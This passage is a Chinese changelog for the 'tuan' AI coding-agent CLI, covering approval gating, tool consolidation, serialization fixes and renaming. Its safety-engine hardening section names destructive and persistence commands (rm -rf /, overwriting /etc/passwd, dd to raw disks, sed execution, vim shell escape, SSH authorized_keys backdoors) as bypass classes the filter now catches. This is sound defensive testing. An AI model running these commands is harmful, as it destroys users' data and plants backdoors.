  时不执行，而是把引擎的 `risk` / `reasons` / `blast_radius` / `suggestions`
  回给前端，由审批弹窗 allow / deny。命令经审批后才执行。
- 新增危险工具审批链路：`create_agent(confirm=...)` 注入回调，触发时经 SSE 推 `approval` 事件，
  前端弹窗把**判定原因 / 影响半径 / 安全替代建议**摊开给用户，`POST /api/approve` 回填结果；
  超时或无 UI 上下文一律 **fail-closed 拒绝**；取消回合时挂起审批自动按拒绝结算。
- **本地服务只绑回环**：`/api/*` 全部无鉴权，新增 `is_loopback()` 检测，
  绑定 `0.0.0.0` 等非回环地址时在控制台打**显著警告**（说明同网络任何人都能读写会话、
  执行 shell、访问工作区文件），与 CLI 的四道闸门同一条逻辑。

**四、工作台能力补全**
- **右侧面板**（Ctrl+B）：文件树（可进入子目录，路径越界一律拒绝）/ git diff /
  上下文与 token 用量（估算，含占比条）/ MCP server 状态 / 安全详情。
- **`@` 引用文件**：输入 `@` 弹出工作区文件下拉（支持 `dir/` 前缀），↑↓ 选择、Enter/Tab 插入。
- **`!` 执行 shell**：输入 `!命令` 直接执行，高危先弹审批。
- **会话分支（fork）**：会话行新增 ⑂ 按钮，可整体或按切点分叉，原会话不受影响。
- **Markdown 表格**：补 `| a | b |` + 分隔行渲染（CLI 常用表格此前会退化成竖线文本）。
- **i18n**：Web UI 字符串抽入 CLI 同一份 locale（新增 `web.*` 共 23 键 × 10 语言），
  由 `/api/info` 下发、前端按 `data-i18n` 应用，与"10 语言本地化"的口径对齐。

**五、无缝升级**
- 会话持久化格式、既有 `/api/*` 接口与响应字段**全部保持兼容**，老会话不受影响；
  新能力为纯增量（新增端点 + 新增可选字段）。旧主题键一次性迁移。
- 回归测试：`tests/test_web_workbench.py`（25 项）+ `tests/test_web_server.py` 扩充
  （含 P0/P1 回归断言与"旧 CSS 已移除"断言）。

### 修复：文档数字校验器盲区 + i18n 缺键 + 打包丢资源

**一、`verify_doc_numbers.py` 存在盲区，10 个 README 里 3 份长期停在旧数字**
- 原正则 `(\d+)\s*(?:供应商)` 要求数字与名词之间只有空白，但中文实际写作
  **「55 家供应商」**（中间夹量词"家"）→ 这类断言**根本没被校验到**，脚本仍报"全部一致"。
- 补上可选中缀量词（`家|個|个|社|개|곳|つ|件`）后，**立刻又抓出 3 处此前完全不可见的过期断言**，
  说明盲区比预估更大。
- 修正 10 处过期供应商数（`README_zh-CN` 3 处、`README_zh-GAT` 4 处、`README_ko` 3 处）：
  55 → **57**（与 `ALL_PROVIDERS` 真值一致；其余 7 个 README 已是 57）。

**二、i18n 十语言缺键（8 个 locale 各缺 9 键）**
- `tui.confirm_*`（危险操作确认对话框：标题/提示/底栏/选项/成功/取消/无效输入/确认码提示/确认码不符）
  只加进了 `en` 与 `zh-CN`，其余 **zh-TW / ja / ko / es / pt-BR / fr / de / ru 全缺**，
  `tests/test_i18n.py::test_all_locales_cover_same_keys_as_en` 因此失败。
- 已补齐 8 个 locale × 9 键的完整翻译（不是留空或回退英文）。

**三、`MANIFEST.in` 未跟随包重命名 → sdist 会丢内置资源**
- 包由 `qingxiaotuan` 更名为 `tuan_cli` 后，`pyproject` 的 `package-data` 已更新，
  但 `MANIFEST.in` 仍写 `recursive-include qingxiaotuan/resources ...`。
  后果：**sdist 打包丢失全部内置资源**（SOUL.md / USER_SOUL.md / 内置技能模板，共 29 个文件），
  用户 `pip install` 后首次启动将无技能、无人格。
- 已修正为 `tuan_cli/resources`，并把 `package-data` 扩展名补齐（`*.md` / `*.yaml` / `*.yml` / `*.json`）。

**四、包重命名（`qingxiaotuan` → `tuan_cli`）的其余残留**
- `pyproject.toml` 出现重复入口 `tuan = ...` 两行（过渡别名行的 key 被一并改名）→ 恢复为 `qxt` 别名。
- `LEGACY_COMMAND_NAME` 被改成 `"tuan"`，降级提示变成「`tuan` 已更名为 `tuan`」→ 改回 `"qxt"`。
- venv 的可编辑安装仍指向旧包名（`No module named 'tuan_cli'`）→ 重新 `pip install -e .`。

### 供应商档位标签：`tier = free|cheap|standard` + 免费层筛选

- **`ProviderPreset.tier` 由 int 改为字符串枚举** `free` / `cheap` / `standard`，
  并新增 `tier_rank`（free=0 < cheap=1 < standard=2）供排序；`free_tier: bool` 保留，
  语义收紧为「**注册即用、无需绑卡/实名、有可持续免费额度**（永久免费或每日刷新）」。
  此前 `free_tier=True` 被过度使用（40 家，含需绑卡/仅赠额的平台），无法用于筛选。
- **重分类全部 57 家**：`free` 16 / `cheap` 30 / `standard` 11。
  - 真·免费 16 家：`gemini` `groq` `cerebras` `github-models` `openrouter` `cloudflare`
    `zhipu` `siliconflow` `nvidia-nim` `cohere` `agnes-ai` + 本地 5 家
    （`ollama` `lmstudio` `vllm` `local` `llamacpp`）。
  - 判定依据为各平台官方文档与 2026 年免费额度盘点：Google AI Studio / Groq / Cerebras /
    GitHub Models / OpenRouter / Cloudflare / NVIDIA NIM 均**不要求信用卡**；
    国内直连的 `zhipu`（GLM-Flash 永久免费）与 `siliconflow` 同理。
    需绑卡或仅一次性赠额的（`together` `mistral` `fireworks` `百度千帆` `火山引擎` 等）一律降为 `cheap`。
- **Z.AI 移出免费层**：`zai` 与 `zhipu`（BigModel）**同属智谱一家**，仅端点/结算区域不同
  （国际站需海外账号与支付凭证），不该在免费名单里占两个名额。现归入「国际主流」，
  `tier="cheap"`、`free_tier=False`；国内免费档由 `zhipu` 承担。
  同时把 `opencode-zen` 的分类从「免费层」纠正为「聚合网关」（档位 `cheap`）。
- **`tuan setup` 新增"只看免费层"入口**：向导中在编号处输入 `f` / `free` / `免费`
  即切换到免费层子菜单（列出 16 家，标注 region/本地），新用户不必先掏卡即可首次跑通。
- 新增辅助 API：`free_providers()` / `providers_by_tier(tier)` / `FREE_TIER_NAMES`。
- 回归测试：`tests/test_free_tier_custom.py` 重写（免费 ≥10 家、zai 不在免费层、
  `tier`/`free_tier` 一致性、`tier_rank` 序、setup 免费筛选入口）。

### 工具治理：暴露分层 + 多工具合并（87 → 61 可见）

**背景**：顶层工具已达 87 个，其中大量近义/重复（`git_status`/`git_diff`/`git_log`、
`todo_write`/`todo_read`/`todo_list`、`ext_json_diff`/`ext_json_merge`/`ext_json_pointer`…），
全部塞进每次请求既侵占上下文，也放大弱模型产出错格式调用的概率。

**一、暴露分层（新增第二条正交轴）**
- 新增 `tools/tiers.py`：**core**（最小开发闭环，始终暴露）/ **extended**（常用增强）/
  **deferred**（长尾专用，默认不暴露但**仍可按名调用**）。
- `ToolRegistry.schemas(exposure=...)` 支持档位过滤；新增 CLI `--tools`
  （`minimal` / `standard` / `full` / `auto`），`auto` 按模型能力启发式解析
  （弱模型如 `*-flash-lite` / `*:7b` → minimal；强模型/未知 → standard，**只降不升**）。
- 新增 `tool_search` 元工具：模型遇到"要做长尾事但工具列表里没有"时按关键词检索，
  拿到完整参数 schema 后**直接调用** —— 工具总数可继续增长，而单次请求的 schema 数量恒定。
- 配置项 `tools.exposure`（默认 `standard`）。注意：这与既有 `--allowed-tools`（**权限**轴：
  能否免确认）**语义正交，互不影响**。

**二、多工具合并（轻量 + 能力零折扣）**
- 新增 `tools/consolidate.py` + `ToolRegistry.merge()`：把 N 个功能重叠的工具并成**一个**
  按 `op` 分发的复合入口。
  - **轻量**：N 个 schema → 1 个（`op` 枚举 + 参数并集）；
  - **零折扣**：每个操作原样分发到**原来的 handler**，底层实现一行未改（只加路由，不重写逻辑）；
  - **更强**：单一入口收敛同类操作，弱模型不必在近义工具间纠结；权限旗标取**最严**口径
    （任一成员 `dangerous` → 复合危险；全部只读 → 复合只读），合并不放松任何判定；
  - **向后兼容**：成员降级为**隐藏别名** —— 不再暴露、不被检索，但**仍可按名调用**，
    旧脚本/旧会话/既有测试不受影响。
- 本轮合并 16 个家族：`git` / `todo` / `skill` / `memory` / `ext_json` / `ext_crypto` /
  `ext_index` / `ext_rules` / `sandbox` / `codedev` / `image` / `templates` /
  `find` / `code_review` / `delete` / `background`；另隐藏纯重复项 `list_agents`
  （与 `agents_list` 功能重合）。
- **效果**：可见工具 **87 → 61（-30%）**；standard 档 **46 → 33**，full 档 **86 → 60**；
  42 个旧名降级为可调用别名。系统提示中引用旧工具名处（`skill_read` / `skill_save` /
  `todo_write`）已同步改为复合入口写法。
- 回归测试：`tests/test_tool_consolidation.py`（15 项）+ `tests/test_tool_exposure_tiers.py`（17 项）。

### 命令别名降级提示 + 配置目录迁移到 `~/.tuan`

- **`qxt` 别名降级提示**：以旧命令名启动时 stderr 打一行
  `[tuan] 提示: 命令 qxt 已更名为 tuan…`（不阻断执行）；`python -m` / 测试调用不受影响。
- **配置目录 `~/.qingxiaotuan` → `~/.tuan`**：`APP_DIR_NAME` 更新；环境变量支持
  `TUAN_HOME`（新）与 `QXT_HOME`（兼容）。
- **自动迁移（不静默切换）**：`config/loader.py::migrate_legacy_home()` —— 新目录不存在
  而旧目录（`~/.qingxiaotuan` / `~/.qxt`）存在时，**整目录复制**并打 stderr 提示；
  **旧目录保留不删**，由用户确认后自行清理，杜绝不可逆的数据丢失。
- 项目级设置路径同时兼容 `<project>/.tuan/settings.json`（新）与
  `<project>/.qingxiaotuan/settings.json`（旧）。
- 全仓 88 个文件的目录引用（`~/.qingxiaotuan/...` → `~/.tuan/...`）同步更新；
  仅 `defaults.py` / `loader.py` / `managed.py` 中的"旧目录"常量与兼容回退保留原值。

### 修复：tool_call 序列化缺 `type: "function"`（严格端点 400 的根因）

- **症状**：SenseNova 等多轮对话返回 `400 invalid tool_call type`；表现为"第 3 轮左右必崩"。
- **根因（已用 payload dump 取证）**：assistant 历史消息的 `tool_calls` 每项**缺 `type` 字段**。
  OpenAI 兼容规范要求 `{"id", "type": "function", "function": {name, arguments}}`，
  而三处构造点全部漏写：
  - `core/agent.py::_parse_assistant_message`（主路径）
  - `arch/execution.py`（ReAct 循环）
  - `core/event_sourcer.py`（事件溯源重建历史）

  这是**核心序列化缺陷，与供应商无关**——任何严格 OpenAI 兼容端点都会拒；
  此前"修掉第 3 次请求必崩"只是掩盖了触发条件（历史累积后严格校验才暴露），未触及根因。
- **修复**：
  1. 三处构造点补齐 `"type": "function"`；
  2. **纵深防御**：在适配器唯一出口 `openai_compat.chat()` 增加
     `_ensure_tool_call_types()`——自动补齐缺失的 `type`（copy-on-write，不改动已合规项、
     不污染 Agent 持有的原始 messages、幂等），未来任何新增构造点都不会再漏。
- **取证与回归**：`tests/test_tool_call_serialization.py`（7 项）—— 5 轮 × 2~3 组 tool_call
  的累积历史整体合规、`tool_call_id` 与 `tool_calls.id` 一一对应、适配器补齐幂等且不污染原对象。
- **横向结论**：缺陷位于供应商适配器**之前**的核心序列化层，故非 SenseNova 特有；
  换任何供应商都会命中同一份不合规 payload。
- **旁证**：当前顶层工具 **87 个**（非 60+）；工具数量与本缺陷正交（缺陷在历史消息，
  不在 tools 列表），但 87 个工具的规模会放大弱模型产出错格式调用的概率。
  注：`--allowed-tools` 是**权限白名单**（免确认），不裁剪发给模型的工具数量；
  目前无内置"最小工具集"开关。

### 命令体系统一：`qxt` → `tuan` (2026-10-07)

- **用户可见命令全部改为 `tuan`**：入口点 `pyproject.toml`、`prog="tuan"`、`CLI_NAME`、
  帮助文本 / docstring / 错误提示 / 示例，共 **209 个文件、约 1751 处**；README 10 语言、
  ARCHITECTURE / CAPABILITY-MATRIX / SECURITY 等文档同步。
- **启动脚本改名**：`qxt.bat` → `tuan.bat`、`qxt-desktop.bat` → `tuan-desktop.bat`，
  `install.ps1` 的 PATH 校验与提示同步。
- **过渡别名**：`[project.scripts]` 同时保留 `qxt = "qingxiaotuan.cli:main"`，
  旧命令仍可用；如需硬切换，删除该行即可。
- **有意保留（非命令，改动会破坏兼容/路径）**：
  - `.qxt/` 项目上下文目录（`project_layer.DIR_NAME`、`todo.json` / `plan.md` / `handoffs.json` 等落盘位置）
  - `.qxt.md` 上下文文件名（对标 `CLAUDE.md`，用户既有文件不可迁移）
  - `mcp.servers.tuan` 服务器名（代码注册为 `tuan`，文档已同步）
  - `qxt-全面测评-20260927.html` 已跟踪的测评文档文件名
  - 包名 `qingxiaotuan` 与 `QXT_HOME` 环境变量（改名会破坏用户配置与全部 import）
- 验证：`tuan --version` / `tuan --help` / `tuan models --help` 正常，`usage: tuan`；
  `qxt` 别名仍返回 `tuan 0.3.0`。

### 修复：TUI 信任确认对话框"又没了" (2026-10-07)

- **根因**：`cmd_chat._boot` 以 `hasattr(tui, "prompt_trust")` 判断是否显示"首次访问未知目录"
  的信任确认卡片；`prompt_trust` 在一次 TUI 重写中被**误删**，导致 hasattr 恒为 False、
  确认对话框被静默跳过（用户观感"对话框又没了"）。
- **恢复**：`QxtTUI.prompt_trust()` / `_resolve_trust()` / `_render_trust_confirm()`
  及 4 处渲染钩子（对话区 / 顶栏 / 底栏 / 输入提交），10 语言的 `tui.trust_*` i18n 键本就完好。
- **防回归**：新增 `tests/test_tui_trust_dialog.py`（7 项）锁定契约——方法必须存在、
  挂起态生效、y/n 正确回调、非法输入不消费确认态、卡片渲染带边框。

### 安全引擎：第四轮红队自查加固 (2026-10-06)

- **P0 口径统一**：`SafetyEngine.score()`（引擎进程 / `analyze` 入口）此前未复用
  `is_hard_redline()`，导致同一命令 `is_redline=True` 而 `score()=none`
  （如 `python -c "os.system('rm -rf /')"`、`ln -sf /dev/null /etc/passwd`、`shutdown -h now`）。
  现以 `is_hard_redline` 为硬红线单一来源，`score()` 命中即 critical。
- **修复 9 类真实绕过**（自建 27 条不在既有矩阵内的载荷实测发现）：
  跨语言文件删除 API（Ruby `File.delete` / `Dir.rmdir`、PHP `unlink`、Node `require('fs').rmSync`）、
  `blkdiscard`、`dd` 写 LVM/device-mapper/`disk/by-id` 裸设备、`dd` 反斜杠续行跨行书写、
  PowerShell `Remove-Item` 旗标顺序无关 + `Get-ChildItem -Recurse | Remove-Item`、
  GNU sed `s///e` 执行汇（含转义分隔符 `\/`）、`~/.ssh/authorized_keys` 持久化后门、
  编辑器 shell 逃逸（`vim -c '!cmd'`）。
- **回归测试**：新增 `tests/test_safety_redteam_scoring.py`（5 项，含良性不误伤）。
- **复测**：10k 对抗基准 **漏放 0 / 拦截 100% / 误杀 16（1.5%）**；绕过矩阵 **绕过 0 / 误杀 1**
  （与基线一致，无新增误杀）；安全相关 212 项用例全通过。

### 可维护性：巨型文件拆分 (2026-10-06)

- `ext/safety_redline.py` **1556 → 1144 行**：四档模式库（CRITICAL/HIGH/MEDIUM/EXTREME + `_RAW_DISK`）
  抽到新模块 `ext/safety_patterns.py`（469 行，纯数据）；`safety_redline` import 后 re-export，
  既有引用路径不变。
- `cli/cmd_chat.py` **1302 → 868 行**：`cmd_model` 及 12 个辅助函数（约 455 行）拆到
  新模块 `cli/cmd_model.py`；`cmd_chat` re-export 保持既有引用，`commands.py::_CMD_SOURCES`
  路由改指 `.cmd_model`。拆分中修复一处真实缺陷：`cmd_model` 依赖 `cmd_chat.build_kernel`，
  拆分后补上同名惰性包装（否则热切换路径 `NameError`）。

### 仓库卫生 (2026-10-06 ~ 10-07)

- `.gitignore` 新增 `claude-desktop-app/`（本地在研桌面套壳，Non-Commercial 许可，与主仓 MIT 不同源）
  与根级 `/_*`（约定 `_` 前缀 = 一次性脚本 / 抓取产物）。
- 归档根目录 30 个临时脚本 / 产物到 `_repo_archive/scratch-20261006/`。

